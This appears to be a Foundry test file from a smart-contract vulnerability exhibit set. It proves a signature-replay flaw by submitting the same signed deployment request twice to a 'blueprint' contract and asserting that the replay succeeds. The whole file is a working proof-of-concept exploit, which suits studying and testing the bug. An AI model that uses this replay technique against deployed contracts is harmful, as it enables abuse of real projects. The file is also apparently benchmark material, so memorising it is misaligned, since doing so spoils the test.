// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9019_L04_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        uint256 pk = 0xA11CE;
        address attacker = address(0xBEEF);
        _attacker(attacker);

        bytes32 pid = keccak256("replay-project-l04");
        string memory proposal = "base64Proposal";
        string memory url = "https://example.com";

        bytes memory sig = _sign(pk, pid, proposal, url);

        vm.prank(attacker);
        blueprint.createProjectIDAndDeploymentRequestWithSig(pid, proposal, url, sig);

        vm.prank(attacker);
        bool replayOk;
        try blueprint.createProjectIDAndDeploymentRequestWithSig(pid, proposal, url, sig) {
            replayOk = true;
        } catch {
            replayOk = false;
        }

        (, , bytes32[] memory list) = blueprint.getProjectInfo(pid);
        assertTrue(replayOk, "replay reverted");
        assertEq(list.length, 2, "deploymentIdList did not grow");
    }

    function _sign(uint256 pk, bytes32 pid, string memory proposal, string memory url)
        private
        view
        returns (bytes memory)
    {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        return abi.encodePacked(r, s, v);
    }
}
